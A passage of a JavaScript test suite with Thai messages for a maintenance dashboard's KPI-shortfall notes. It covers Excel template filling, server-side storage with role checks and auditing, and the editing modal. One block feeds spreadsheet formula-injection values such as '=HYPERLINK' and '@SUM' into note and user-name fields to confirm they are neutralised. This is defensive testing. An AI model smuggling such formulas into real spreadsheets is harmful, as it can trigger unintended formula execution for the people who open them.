    assert.deepStrictEqual(JJ(K.kpiNoteLines(rows, "pm", 0, NT, 2026)), { lines: ["ก.พ. 69: ช่างลาออก 2 คน งานค้างสะสม"], cut: false }, "เดือนที่ผ่านเป้า (ม.ค.) ไม่เอาโน้ตเก่ามาใส่");
    assert.deepStrictEqual(JJ(K.kpiNoteLines(rows, "pm", 1, NT, 2026).lines), ["ก.พ. 69: จ้างช่างชั่วคราว"], "หัวข้อที่ 2 = การแก้ไข");
    assert.deepStrictEqual(JJ(K.kpiNoteLines(rows, "pm", 2, NT, 2026).lines), [], "หัวข้อที่ยังว่าง = ไม่มีบรรทัด");
    assert.deepStrictEqual(JJ(K.kpiNoteLines(rows, "open", 0, undefined, 2026)), { lines: [], cut: false }, "ไม่มีโน้ตเลยก็ไม่พัง");
    assert.deepStrictEqual(JJ(K.kpiNoteMissing(rows, "breakdown", NT)), [], "เขียนครบสามหัวข้อ");
    assert.deepStrictEqual(JJ(K.kpiNoteMissing(rows, "pm", NT)), [1], "ก.พ. เขียนแค่สองหัวข้อ = ยังไม่ครบ · มี.ค. ไม่มีข้อมูล ไม่นับว่าขาด · ม.ค. ผ่านเป้า ไม่นับ");
    assert.deepStrictEqual(JJ(K.kpiNoteMissing(rows, "open", NT)), [1]); assert.deepStrictEqual(JJ(K.kpiNoteMissing(rows, "repeat", undefined)), [1]);
    const rows3 = rows.slice(); rows3[2] = R({ total: 30, open: 1, repeat: 9, pmPlan: 10, pmDone: 5 });
    const NT3 = { "02": { open: { cause: "ใบ A", fix: "แก้ A", prevent: "กัน A" }, repeat: { cause: "ซ้ำ ก.พ.", fix: "แก้ ก.พ.", prevent: "กัน ก.พ." } },
                  "03": { open: { cause: "ใบ B", fix: "แก้ B", prevent: "กัน B" }, repeat: { cause: "ซ้ำ มี.ค.", fix: "แก้ มี.ค.", prevent: "กัน มี.ค." } } };
    assert.deepStrictEqual(JJ(K.kpiNoteLines(rows3, "repeat", 0, NT3, 2026).lines), ["ก.พ. 69: ซ้ำ ก.พ.", "มี.ค. 69: ซ้ำ มี.ค."], "เรียงตามเดือน");
    const longT = "ก".repeat(400), cap = K.kpiNoteLines(rows, "open", 0, { "02": { open: { cause: longT } } }, 2026);
    assert.ok(cap.cut && cap.lines.length === 6 && cap.lines[5].endsWith("…"), "เกินที่ฟอร์มเว้นไว้ (ชีตใบคงค้าง 6 บรรทัด) ตัดท้ายด้วย …");
    assert.ok(cap.lines.every((l) => l.length <= 70), "ไม่มีบรรทัดไหนยาวกว่าแถวในฟอร์ม");
    assert.strictEqual(cap.lines[1].slice(0, 9), " ".repeat(9), "บรรทัดต่อเยื้องให้ตรงข้อความ ไม่ซ้ำป้ายเดือน");
    const all12 = Array.from({ length: 12 }, () => R({ total: 30, repeat: 30, open: 1, bdMin: 1000, runMin: 10000, pmPlan: 10, pmDone: 0 })), manyN = {};
    for (let i = 1; i <= 12; i++) { const one = { cause: "ก".repeat(100), fix: "ข".repeat(100), prevent: "ค".repeat(100) }; manyN[String(i).padStart(2, "0")] = { breakdown: one, open: one, pm: one, repeat: one }; }
    ["breakdown", "pm", "repeat"].forEach((key) => assert.deepStrictEqual([0, 1, 2].map((idx) => K.kpiNoteLines(all12, key, idx, manyN, 2026).lines.length), [8, 11, 10], key + " เพดานบรรทัดต่อหัวข้อ: สาเหตุ 8 · การแก้ไข 11 · การป้องกัน 10"));
    assert.deepStrictEqual([0, 1, 2].map((idx) => K.kpiNoteLines(all12, "open", idx, manyN, 2026).lines.length), [6, 6, 6], "ชีตใบคงค้างเว้นหัวข้อละ 6 บรรทัด");

    // 4) ลงเซลล์ฟอร์ม: บรรทัดแรก B23/B33/B45 (ชีตใบคงค้าง B38/B44/B50) ต่อลงมาที่เซลล์ถัดไป
    const rep = {}, E2 = K.kpiReportEdits(rows, NT, 2026, rep);
    assert.strictEqual(getE(E2, "pm", "B23").s, "ก.พ. 69: ช่างลาออก 2 คน งานค้างสะสม");
    assert.strictEqual(getE(E2, "pm", "B33").s, "ก.พ. 69: จ้างช่างชั่วคราว", "การแก้ไขลง B33");
    assert.strictEqual(getE(E2, "pm", "B45").s, "", "การป้องกันยังไม่มี = ว่าง ไม่เดาให้");
    assert.strictEqual(getE(E2, "breakdown", "B45").s, "ก.พ. 69: ตรวจน้ำมันเกียร์ทุกเดือน", "การป้องกันลง B45");
    assert.deepStrictEqual(JJ(getE(E2, "repeat", "B23")), { s: "" }, "ตกแต่ยังไม่เขียน = เว้นว่าง");
    assert.deepStrictEqual(JJ(rep.missing), { breakdown: [], open: [1], pm: [1], repeat: [1] }, "รายงานเดือนที่เขียนไม่ครบ (ไว้เตือนตอนส่งออก)");
    assert.strictEqual(rep.cut, undefined);
    const E3 = K.kpiReportEdits(rows3, NT3, 2026);
    assert.strictEqual(getE(E3, "open", "B38").s, "ก.พ. 69: ใบ A"); assert.strictEqual(getE(E3, "open", "B39").s, "มี.ค. 69: ใบ B", "ชีตใบคงค้าง: สาเหตุ B38 ต่อ B39");
    assert.strictEqual(getE(E3, "open", "B44").s, "ก.พ. 69: แก้ A"); assert.strictEqual(getE(E3, "open", "B45").s, "มี.ค. 69: แก้ B", "การแก้ไข B44 ต่อ B45");
    assert.strictEqual(getE(E3, "open", "B50").s, "ก.พ. 69: กัน A"); assert.strictEqual(getE(E3, "open", "B51").s, "มี.ค. 69: กัน B");
    assert.strictEqual(getE(E3, "repeat", "B24").s, "มี.ค. 69: ซ้ำ มี.ค."); assert.strictEqual(getE(E3, "repeat", "B34").s, "มี.ค. 69: แก้ มี.ค.");
    const refsOf = (E, key) => E[key].map((x) => x[0]); assert.strictEqual(new Set(refsOf(E3, "open")).size, refsOf(E3, "open").length, "แต่ละเซลล์ถูกเขียนครั้งเดียว ไม่ทับกันเอง");

    // สร้างเซลล์ที่แม่แบบไม่มี (ชีตใบคงค้าง B44/B50): แทรกตามลำดับคอลัมน์ ยืมสไตล์จากบรรทัดถัดไปในกล่อง
    const XR = '<row r="44" spans="1:13"><c r="A44" s="3" t="s"><v>1</v></c><c r="M44" s="4"/></row><row r="45"><c r="B45" s="9"/></row>';
    const ins = K.xlCell(XR, "B44", { s: "a<b", like: "B45" }, true);
    assert.ok(ins.includes('<c r="A44" s="3" t="s"><v>1</v></c><c r="B44" s="9" t="inlineStr"><is><t xml:space="preserve">a&lt;b</t></is></c><c r="M44" s="4"/>'), "แทรกระหว่าง A กับ M · สไตล์ยืมจาก B45 · escape");
    assert.strictEqual(K.xlCell(XR, "B44", { s: "", like: "B45" }, true), XR, "ไม่มีข้อความ = ไม่สร้างเซลล์");
    assert.strictEqual(K.xlCell(XR, "B44", { s: "x" }, true), XR, "ไม่มี like = ข้ามเหมือนเดิม");
    assert.ok(K.xlCell('<row r="44"><c r="A44"/></row>', "B44", { s: "x", like: "Z1" }, true).endsWith('<c r="B44" t="inlineStr"><is><t xml:space="preserve">x</t></is></c></row>'), "ไม่มีเซลล์ต่อท้าย = ใส่ท้ายแถว · ไม่พบเซลล์อ้างอิง = ไม่มีสไตล์");

    // แพ็กเกจจริงจากแม่แบบ
    const out3 = K.kpiPatchPackage(parts, rows, 2026, NT, {});
    assert.ok(/<c r="B23" s="14" t="inlineStr"><is><t xml:space="preserve">ก\.พ\. 69: ช่างลาออก 2 คน งานค้างสะสม<\/t><\/is><\/c>/.test(out3.parts[K.KPI_SHEETS.pm]), "สาเหตุลง B23 ของชีต PM คงสไตล์เดิมของฟอร์ม");
    assert.ok(/<c r="B33" s="14" t="inlineStr"><is><t xml:space="preserve">ก\.พ\. 69: จ้างช่างชั่วคราว<\/t>/.test(out3.parts[K.KPI_SHEETS.pm]), "การแก้ไขลง B33");
    assert.ok(/<c r="B45" s="\d+" t="inlineStr"><is><t xml:space="preserve">ก\.พ\. 69: ตรวจน้ำมันเกียร์ทุกเดือน<\/t>/.test(out3.parts[K.KPI_SHEETS.breakdown]), "การป้องกันลง B45 ของชีต Breakdown");
    const out4 = K.kpiPatchPackage(parts, rows3, 2026, NT3, {});
    assert.ok(/<c r="B24" s="\d+" t="inlineStr"><is><t xml:space="preserve">มี\.ค\. 69: ซ้ำ มี\.ค\.<\/t>/.test(out4.parts[K.KPI_SHEETS.repeat]), "บรรทัดต่อไปลงเซลล์ที่ฟอร์มมีอยู่แล้ว");
    const op = out4.parts[K.KPI_SHEETS.open];
    assert.ok(/<row r="44"[^>]*>(?:(?!<\/row>)[\s\S])*<c r="A44"[^>]*>(?:(?!<\/row>)[\s\S])*<c r="B44" s="\d+" t="inlineStr"><is><t xml:space="preserve">ก\.พ\. 69: แก้ A<\/t>/.test(op), "ชีตใบคงค้าง: B44 ที่แม่แบบไม่มี ถูกสร้างต่อจาก A44");
    assert.ok(/<row r="50"[^>]*>(?:(?!<\/row>)[\s\S])*<c r="A50"[^>]*>(?:(?!<\/row>)[\s\S])*<c r="B50" s="\d+" t="inlineStr"><is><t xml:space="preserve">ก\.พ\. 69: กัน A<\/t>/.test(op), "B50 เช่นกัน");
    [44, 50].forEach((r) => { const row = new RegExp('<row r="' + r + '"[^>]*>([\\s\\S]*?)</row>').exec(op)[1], cols = [...row.matchAll(/<c r="([A-Z]+)\d+"/g)].map((x) => x[1]); assert.deepStrictEqual(cols, cols.slice().sort((p, q) => p.length - q.length || (p < q ? -1 : 1)), "เซลล์ในแถว " + r + " ต้องเรียงตามคอลัมน์ ไม่งั้น Excel ขอซ่อมไฟล์"); });
    assert.ok(!/ไม่มีข้อมูลจริง|มีแค่การทำ PM/.test(out3.parts[K.KPI_SHEETS.breakdown] + out3.parts[K.KPI_SHEETS.pm]), "ข้อความตัวอย่างเก่าของฟอร์มต้องถูกแทนที่");

    // 5) server: เก็บ/อ่าน/ล้างหมายเหตุ 3 หัวข้อ
    {
      const data = [], audits = [], auth = [];
      let user = { name: "หัวหน้าชล", email: "l@x" };
      sctx.requireAuth_ = (t, role, ro) => { auth.push([role, ro]); if (!t) throw new Error("ต้องเข้าสู่ระบบก่อน"); return user; };
      const sh = { getLastRow: () => data.length + 1,
        getRange: (r, c, n, m) => ({ getValues: () => data.slice(r - 2, r - 2 + n).map((x) => x.slice(c - 1, c - 1 + m)), setValues: (v) => v.forEach((row, i) => { data[r - 2 + i] = row.slice(); }), getValue: () => data[r - 2][c - 1] }),
        appendRow: (r) => data.push(r), deleteRow: (r) => data.splice(r - 2, 1) };
      sctx.sheet_ = (n) => { assert.strictEqual(n, sctx.SHEET_KPINOTE); return sh; };
      sctx.partSheet_ = (n, h) => { assert.strictEqual(n, sctx.SHEET_KPINOTE); assert.deepStrictEqual(JJ(h), ["ปี", "เดือน", "KPI", "สาเหตุ", "ผู้บันทึก", "เวลา", "การแก้ไข", "การป้องกัน"], "คอลัมน์ใหม่ต่อท้ายเสมอ"); return ""; };
      const rd = (r) => ({ "ปี": r[0], "เดือน": r[1], "KPI": r[2], "สาเหตุ": r[3], "ผู้บันทึก": r[4], "เวลา": r[5], "การแก้ไข": r[6], "การป้องกัน": r[7] });
      sctx.partsRead_ = () => data.map(rd);
      sctx.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
      sctx.SpreadsheetApp = { flush() {} };
      sctx.writeAudit_ = (...a) => audits.push(a);
      const N = (c, f, p) => ({ cause: c, fix: f, prevent: p });

      assert.throws(() => sctx.apiKpiNoteSet("", 2026, 2, "pm", N("x")), /เข้าสู่ระบบ/, "ต้องล็อกอินก่อนเขียน");
      assert.throws(() => sctx.apiKpiNotes("", 2026), /เข้าสู่ระบบ/, "ต้องล็อกอินก่อนอ่าน");
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 13, "pm", N("x")), /ปีหรือเดือน/);
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 1.5, "pm", N("x")), /ปีหรือเดือน/);
      assert.throws(() => sctx.apiKpiNoteSet("t", 1999, 2, "pm", N("x")), /ปีหรือเดือน/);
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 2, "mttr", N("x")), /ไม่รู้จัก KPI/, "รับเฉพาะ 4 KPI ของฟอร์ม");
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 2, "pm", N("ก".repeat(401))), /สาเหตุยาวเกิน/);
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 2, "pm", N("", "ก".repeat(401))), /การแก้ไขยาวเกิน/, "เพดานนับแยกทุกหัวข้อ");
      assert.throws(() => sctx.apiKpiNoteSet("t", 2026, 2, "pm", N("", "", "ก".repeat(401))), /การป้องกันยาวเกิน/);
      assert.strictEqual(data.length, 0, "ที่ถูกปฏิเสธต้องไม่เขียนอะไรลงชีต");

      auth.length = 0;
      const r1 = sctx.apiKpiNoteSet("t", 2026, 2, "pm", N("  ช่างลาออก\n 2 คน ", " จ้างชั่วคราว ", "ตรวจแผนทุกเดือน"));
      assert.deepStrictEqual(auth[0], ["LEAD", undefined], "เขียนได้หัวหน้างานขึ้นไป และ TV/DCC (อ่านอย่างเดียว) เขียนไม่ได้");
      assert.deepStrictEqual(JJ(r1.note), N("ช่างลาออก 2 คน", "จ้างชั่วคราว", "ตรวจแผนทุกเดือน"), "ย่อช่องว่าง/ขึ้นบรรทัดเป็นช่องว่างเดียว ตัดหัวท้าย");
      assert.deepStrictEqual(JJ(data[0].slice(0, 5)), ["2026", "02", "pm", "ช่างลาออก 2 คน", "หัวหน้าชล"]);
      assert.deepStrictEqual(JJ([data[0][6], data[0][7]]), ["จ้างชั่วคราว", "ตรวจแผนทุกเดือน"], "การแก้ไข/การป้องกันอยู่คอลัมน์ท้าย");
      assert.ok(/^\d{4}-\d\d-\d\dT/.test(data[0][5]), "เวลาเป็น ISO");
      sctx.apiKpiNoteSet("t", 2026, 2, "pm", N("ช่างลาออก 3 คน", "", ""));
      assert.strictEqual(data.length, 1, "เดือน+KPI เดิม = แก้แถวเดิม ไม่เพิ่มแถว");
      assert.deepStrictEqual(JJ([data[0][3], data[0][6], data[0][7]]), ["ช่างลาออก 3 คน", "", ""], "ส่งมาว่าง = ล้างช่องนั้น");
      sctx.apiKpiNoteSet("t", 2026, 2, "breakdown", N("", "เปลี่ยนเกียร์", ""));
      assert.strictEqual(data.length, 2, "เขียนแค่หัวข้อเดียวก็เก็บได้");
      sctx.apiKpiNoteSet("t", 2026, 3, "pm", N("รอแผน")); sctx.apiKpiNoteSet("t", 2025, 2, "pm", N("ปีก่อน"));
      assert.strictEqual(data.length, 4);
      data.push(["2026", "02", "zzz", "KPI ที่ไม่มีในฟอร์ม", "x", "t", "", ""], [2026, 4, "open", "ชีตแปลงเป็นตัวเลข", "x", "t"]);   // แถวหลังเป็นชีตเก่าที่ยังไม่มีคอลัมน์ใหม่
      auth.length = 0;
      const got = JJ(sctx.apiKpiNotes("t", 2026));
      assert.deepStrictEqual(auth[0], [undefined, true], "อ่านได้ทุกคนที่ล็อกอิน (DCC ดูได้)");
      assert.deepStrictEqual(Object.keys(got).sort(), ["02", "03", "04"]);
      assert.strictEqual(got["02"].pm.cause, "ช่างลาออก 3 คน"); assert.strictEqual(got["02"].pm.by, "หัวหน้าชล"); assert.strictEqual(got["02"].breakdown.fix, "เปลี่ยนเกียร์"); assert.strictEqual(got["02"].breakdown.cause, "");
      assert.ok(!("zzz" in got["02"]), "KPI ที่ไม่รู้จักถูกข้าม");
      assert.deepStrictEqual([got["04"].open.cause, got["04"].open.fix, got["04"].open.prevent], ["ชีตแปลงเป็นตัวเลข", "", ""], "ปี/เดือนที่ Sheets แปลงเป็นตัวเลข และแถวที่ยังไม่มีคอลัมน์ใหม่ ก็อ่านได้");
      assert.deepStrictEqual(Object.keys(JJ(sctx.apiKpiNotes("t", 2025))), ["02"], "แยกตามปี");
      assert.deepStrictEqual(JJ(sctx.apiKpiNotes("t", 2030)), {});

      const n0 = data.length;
      sctx.apiKpiNoteSet("t", 2026, 3, "pm", N("   ", "", " "));
      assert.strictEqual(data.length, n0 - 1, "ครบสามช่องว่าง = ลบแถวของเดือนนั้น");
      assert.ok(!("03" in JJ(sctx.apiKpiNotes("t", 2026))));
      sctx.apiKpiNoteSet("t", 2026, 9, "pm", N());
      sctx.apiKpiNoteSet("t", 2026, 9, "pm", undefined);
      assert.strictEqual(data.length, n0 - 1, "ล้างของที่ไม่มีอยู่ไม่ทำอะไร");

      user = { name: "=HYPERLINK(\"x\")", email: "e@x" };
      sctx.apiKpiNoteSet("t", 2026, 5, "repeat", N("=1+1", "=2+2", "@SUM(1)"));
      const last = data[data.length - 1];
      assert.ok(/^'=/.test(last[3]) && /^'=/.test(last[4]) && /^'=/.test(last[6]) && /^'@/.test(last[7]), "ขึ้นต้นด้วย = หรือ @ ต้องไม่กลายเป็นสูตร ทั้งสามช่องและชื่อผู้บันทึก");

      const na = audits.length;
      sctx.apiKpiNoteSet("t", 2026, 2, "breakdown", N("", "เปลี่ยนเกียร์", ""));
      assert.strictEqual(audits.length, na, "ข้อความเดิมไม่ลง audit ซ้ำ");
      sctx.apiKpiNoteSet("t", 2026, 2, "breakdown", N("", "เปลี่ยนเกียร์ใหม่", "ตรวจทุกเดือน"));
      assert.deepStrictEqual(JJ(audits[audits.length - 1][2]), [{ field: "การแก้ไข", oldValue: "เปลี่ยนเกียร์", newValue: "เปลี่ยนเกียร์ใหม่" }, { field: "การป้องกัน", oldValue: "", newValue: "ตรวจทุกเดือน" }], "audit เก็บค่าเก่า-ใหม่เฉพาะช่องที่เปลี่ยน");
      assert.strictEqual(audits[audits.length - 1][1], "2026-02");

      assert.strictEqual(code4.split("partSheet_(SHEET_KPINOTE, KPINOTE_HEAD)").length, 4, "setup, upgradeSheet และตอนเขียนครั้งแรกต้องสร้างชีต");
      assert.ok(/function apiKpiNoteSet\(token, year, month, key, note\) \{\s*var u = requireAuth_\(token, 'LEAD'\);/.test(code4) && /function apiKpiNotes\(token, year\) \{\s*requireAuth_\(token, undefined, true\);/.test(code4));
    }

    // 6) หน้าจอ: ปุ่มบนการ์ด + หน้าต่างสามช่อง · บันทึกตอนออกจากช่อง · ล้มแล้วข้อความไม่หาย
    {
      const i0 = app4.indexOf("const KPI_COLS"), i1 = app4.indexOf("async function exportKpiReport");
      const j0 = app4.indexOf("let kpiNotes = {};"), j1 = app4.indexOf("/* ─────────── Chart.js ─────────── */");
      assert.ok(i0 > 0 && i1 > i0 && j0 > 0 && j0 < i0 && j1 > j0, "หาบล็อกไม่เจอ");
      const cls = () => { const s = new Set(["hidden"]); return { add: (c) => s.add(c), remove: (c) => s.delete(c), has: (c) => s.has(c) }; };
      const ui = { kwTitle: { textContent: "" }, kwSub: { textContent: "" }, kwBody: { innerHTML: "" }, kwModal: { classList: cls() } };
      const toasts = [], focused = [], redraws = [];
      const st = { calls: [], lead: true, per: { year: 2024, month: "" }, store: { "02": { pm: { cause: "ช่างลาออก", fix: "จ้างชั่วคราว", prevent: "ตรวจรอบแผน" } } } };
      const ESC = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
      const clean = (s) => String(s ?? "").replace(/\s+/g, " ").trim();
      const ctx = { $: (s) => (s === "#kwTitle" ? ui.kwTitle : s === "#kwSub" ? ui.kwSub : s === "#kwBody" ? ui.kwBody : s === "#kwModal" ? ui.kwModal
          : s === "#kwBody textarea:not([disabled])" ? (/<textarea[^>]* disabled/.test(ui.kwBody.innerHTML) || !/<textarea/.test(ui.kwBody.innerHTML) ? null : { focus: () => focused.push(1) }) : null),
        renderDashboard: () => redraws.push(1), toast: (m) => toasts.push(m), MONTHS: () => ["ม.ค.", "ก.พ.", "มี.ค."], yearLabel: (y) => y + 543,
        esc: (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ESC[c]), isLead: () => st.lead, isUnlocked: () => true, period: () => st.per, kpiOnly: true, ME: { name: "ชล" },
        gsAuth: async (...a) => { st.calls.push(a); if (a[0] === "apiKpiNotes") { if (st.fail) throw new Error(st.fail); return st.store; } return { note: { cause: clean(a[4].cause), fix: clean(a[4].fix), prevent: clean(a[4].prevent) } }; } };
      vm.createContext(ctx);
      vm.runInContext(app4.slice(i0, i1) + "\n" + app4.slice(j0, j1) + "\nthis.api = { kwCardState, kwBtn, openKwModal, closeKwModal, saveKpiWhy, getNotes: () => kpiNotes, setNotes: (v) => { kpiNotes = v; }, busy: kpiNotesBusy, dirty: () => kwDirty };", ctx);
      const U = ctx.api, Y = (o) => Object.assign({ total: 30, bdMin: 0, runMin: 0, open: 0, repeat: 0, pmPlan: 0, pmDone: 0 }, o);
      const months = new Array(12).fill(null);
      months[0] = Y({ bdMin: 200, runMin: 10000, pmPlan: 10, pmDone: 10, repeat: 2 });                         // ผ่านทั้งหมด
      months[1] = Y({ total: 20, bdMin: 600, runMin: 10000, open: 3, repeat: 3, pmPlan: 10, pmDone: 9 });      // ตกทั้ง 4
      months[2] = Y({ repeat: 5 });                                                                            // ตกเฉพาะซ่อมซ้ำ
      ctx.kpiMonthRows = (y, upTo) => months.map((r, i) => (i + 1 > upTo ? null : r));

      PENDING.push((async () => {
        // โหลดหมายเหตุของปีครั้งเดียว (วาดการ์ดหลายรอบไม่ยิงซ้ำ) แล้วสั่งวาดหน้าใหม่ให้ปุ่มรู้สถานะ
        U.setNotes({});
        const s0 = JJ(U.kwCardState({ year: 2024, month: "" }));
        U.kwCardState({ year: 2024, month: "" });
        assert.deepStrictEqual(st.calls.map((c) => c.join()), ["apiKpiNotes,2024"], "ยังไม่เคยโหลดปีนี้ = โหลดครั้งเดียว");
        assert.strictEqual(s0.repeat.lacking, null, "ยังไม่ได้โหลด = ไม่รู้ว่าขาดกี่รายการ");
        await new Promise((r) => setTimeout(r, 0));
        assert.strictEqual(redraws.length, 1, "โหลดเสร็จสั่งวาดหน้าใหม่ครั้งเดียว");
        // ปุ่ม: เฉพาะ KPI ที่ตก · ขาด = ไม่ครบสามหัวข้อ
        assert.deepStrictEqual(JJ(U.kwCardState({ year: 2024, month: "" })), { breakdown: { n: 1, lacking: 1 }, open: { n: 1, lacking: 1 }, pm: { n: 1, lacking: 0 }, repeat: { n: 2, lacking: 2 } }, "PM ก.พ. เขียนครบสามหัวข้อ = ไม่ขาด");
        assert.deepStrictEqual(JJ(U.kwCardState({ year: 2024, month: "01" })), {}, "เดือนที่ผ่านหมด = ไม่มีปุ่มสักการ์ด");
        assert.deepStrictEqual(Object.keys(JJ(U.kwCardState({ year: 2024, month: "03" }))), ["repeat"], "เลือกเดือน = เฉพาะที่ตกในเดือนนั้น");
        U.getNotes()[2024]["02"].pm.prevent = "";
        assert.strictEqual(U.kwCardState({ year: 2024, month: "02" }).pm.lacking, 1, "ว่างแค่หัวข้อเดียวก็ยังไม่ครบ");
        U.getNotes()[2024]["02"].pm.prevent = "ตรวจรอบแผน";
        assert.ok(/class="kw-btn need" data-kw-open="repeat">✎ ระบุสาเหตุ \(2\)</.test(U.kwBtn("repeat", { n: 2, lacking: 2 })));
        assert.ok(/class="kw-btn" data-kw-open="pm">✓ ระบุครบแล้ว</.test(U.kwBtn("pm", { n: 1, lacking: 0 })));
        assert.ok(/>✎ ระบุสาเหตุ</.test(U.kwBtn("pm", { n: 1, lacking: null })) && U.kwBtn("pm", undefined) === "", "ไม่ตกเป้า = ไม่มีปุ่ม");
        st.lead = false; assert.ok(/>ดูสาเหตุ</.test(U.kwBtn("pm", { n: 1, lacking: 1 })), "ไม่ใช่หัวหน้างานดูได้อย่างเดียว"); st.lead = true;

        // โหลดล้ม: ไม่ยิงซ้ำเอง · กดปุ่มเปิดหน้าต่าง = บอกเหตุผลและลองใหม่
        U.setNotes({}); st.per = { year: 2025, month: "" }; st.fail = "ออฟไลน์"; st.calls.length = 0;
        U.kwCardState(st.per);
        await new Promise((r) => setTimeout(r, 0));
        assert.strictEqual(U.busy[2025], "ออฟไลน์"); U.kwCardState(st.per);
        assert.strictEqual(st.calls.length, 1, "โหลดล้มแล้วไม่วนยิงซ้ำเอง");
        toasts.length = 0; st.fail = ""; U.openKwModal("repeat");
        assert.ok(toasts.length === 1 && /ออฟไลน์/.test(toasts[0]) && ui.kwModal.classList.has("hidden"), "บอกเหตุผล ไม่เปิดหน้าต่างเปล่า");
        assert.strictEqual(st.calls.length, 2, "กดปุ่มอีกครั้ง = ลองโหลดใหม่");
        await new Promise((r) => setTimeout(r, 0));
        st.per = { year: 2024, month: "" };

        // หน้าต่าง: ยังโหลดไม่เสร็จ · เฉพาะ KPI ที่กด · สามช่องต่อกล่อง · ดูอย่างเดียว
        U.setNotes({}); toasts.length = 0; U.busy[2024] = true;
        U.openKwModal("repeat");
        assert.ok(toasts.length === 1 && /กำลังโหลด/.test(toasts[0]) && ui.kwModal.classList.has("hidden"), "ยังโหลดไม่เสร็จ → ไม่เปิดหน้าต่างเปล่า"); delete U.busy[2024];
        U.setNotes({ 2024: { "02": { repeat: { cause: "ซ้ำเดิม", fix: "แก้เดิม", prevent: "", by: "ชล" } } } });
        U.openKwModal("repeat");
        const kb = ui.kwBody.innerHTML, kk = [...kb.matchAll(/data-kw="([^"]+)"/g)].map((m) => m[1]);
        assert.deepStrictEqual(kk, ["2024|02|repeat", "2024|03|repeat"], "เฉพาะซ่อมซ้ำ (ไม่ปน KPI อื่นของเดือนเดียวกัน)");
        assert.strictEqual((kb.match(/<textarea/g) || []).length, 6, "2 กล่อง × 3 ช่อง");
        assert.deepStrictEqual([...kb.matchAll(/data-f="(\w+)"/g)].slice(0, 3).map((m) => m[1]), ["cause", "fix", "prevent"]);
        assert.ok(/1\) สาเหตุ <span class="kw-en">\(Cause\)/.test(kb) && /2\) การแก้ไข <span class="kw-en">\(Corrective Action\)/.test(kb) && /3\) การป้องกัน <span class="kw-en">\(Preventive Action\)/.test(kb), "หัวข้อตรงกับฟอร์ม");
        assert.ok(/data-f="cause"[^>]*>ซ้ำเดิม<\/textarea>/.test(kb) && /data-f="fix"[^>]*>แก้เดิม<\/textarea>/.test(kb), "โชว์ที่เคยบันทึกไว้");
        assert.ok(!ui.kwModal.classList.has("hidden") && /ซ่อมซ้ำ/.test(ui.kwTitle.textContent) && /ทั้งปี 2567/.test(ui.kwSub.textContent) && focused.length === 1, "เปิด · ชื่อ · ช่วง · โฟกัสช่องกรอก");
        st.lead = false; U.openKwModal("repeat");
        assert.strictEqual((ui.kwBody.innerHTML.match(/<textarea[^>]* disabled/g) || []).length, 6, "ไม่ใช่หัวหน้างาน (เช่น DCC) = ช่องกรอกถูกปิด"); st.lead = true;
        st.per = { year: 2024, month: "03" }; U.openKwModal("pm");
        assert.ok(/ไม่มีรายการที่ตกเป้า/.test(ui.kwBody.innerHTML), "KPI ที่ไม่ตกเป้าในช่วงนั้นบอกตรง ๆ");
        st.per = { year: 2024, month: "" };

        // ปิดหน้าต่าง: วาดหน้าใหม่เฉพาะเมื่อมีการบันทึก
        U.closeKwModal(); redraws.length = 0;
        U.openKwModal("repeat"); U.closeKwModal();
        assert.ok(ui.kwModal.classList.has("hidden") && redraws.length === 0 && !U.dirty(), "ปิดโดยไม่ได้บันทึก = ไม่วาดหน้าใหม่");

        // บันทึก: ส่งครบสามช่องของกล่องนั้น · ปี/เดือน/KPI มาจากกล่อง
        U.openKwModal("repeat");
        const tas = [["cause", "  ซ้ำ\n เดิม "], ["fix", "แก้ใหม่"], ["prevent", ""]].map(([f, v]) => ({ dataset: { f }, value: v }));
        const msg = { className: "kw-msg", textContent: "" }, item = { dataset: { kw: "2024|03|repeat" }, querySelector: () => msg, querySelectorAll: () => tas };
        tas.forEach((t) => { t.closest = () => item; });
        st.calls.length = 0;
        await U.saveKpiWhy(tas[1]);
        assert.deepStrictEqual(JJ(st.calls), [["apiKpiNoteSet", 2024, 3, "repeat", { cause: "  ซ้ำ\n เดิม ", fix: "แก้ใหม่", prevent: "" }]], "ส่งทั้งสามช่องของกล่องที่แก้");
        assert.strictEqual(tas[1].value, "แก้ใหม่"); assert.strictEqual(tas[0].value, "  ซ้ำ\n เดิม ", "ช่องอื่นที่ผู้ใช้อาจกำลังพิมพ์อยู่ ไม่ถูกเขียนทับ");
        assert.deepStrictEqual(JJ(U.getNotes()[2024]["03"].repeat), { cause: "ซ้ำ เดิม", fix: "แก้ใหม่", prevent: "", by: "ชล", at: U.getNotes()[2024]["03"].repeat.at }, "แคชได้ค่าที่ server ทำความสะอาดแล้ว");
        assert.strictEqual(msg.textContent, "✓ บันทึกแล้ว"); assert.strictEqual(U.dirty(), true);
        tas.forEach((t) => { t.value = "  "; });
        await U.saveKpiWhy(tas[0]);
        assert.ok(!U.getNotes()[2024]["03"].repeat, "ล้างครบสามช่อง = ลบหมายเหตุ");
        U.getNotes()[2024]["03"].repeat = { cause: "เดิม", fix: "", prevent: "" };
        ctx.gsAuth = async () => { throw new Error("ต้องเป็นหัวหน้างานขึ้นไป"); };
        tas[0].value = "พิมพ์ค้างไว้"; await U.saveKpiWhy(tas[0]);
        assert.ok(msg.className === "kw-msg err" && /บันทึกไม่สำเร็จ: ต้องเป็นหัวหน้างาน/.test(msg.textContent), "บอกเหตุผลที่ช่อง");
        assert.strictEqual(tas[0].value, "พิมพ์ค้างไว้", "ล้มแล้วข้อความที่พิมพ์ต้องไม่หาย");
        assert.strictEqual(U.getNotes()[2024]["03"].repeat.cause, "เดิม", "ล้มแล้วแคชไม่เปลี่ยน");
        redraws.length = 0; U.closeKwModal();
        assert.ok(redraws.length === 1 && !U.dirty(), "บันทึกแล้วปิด → วาดหน้าใหม่ครั้งเดียวให้ปุ่มสะท้อนสถานะใหม่");
      })());
    }

    // 7) ผูกกับหน้าเว็บ/ส่งออก
    assert.ok(!/kpiWhy/.test(idx4) && !/kpiWhy|paintKpiWhy|kwHead/.test(app4.replace(/saveKpiWhy/g, "")), "แผนท้ายหน้าถูกตัดออก เหลือช่องกรอกบนการ์ดที่เดียว");
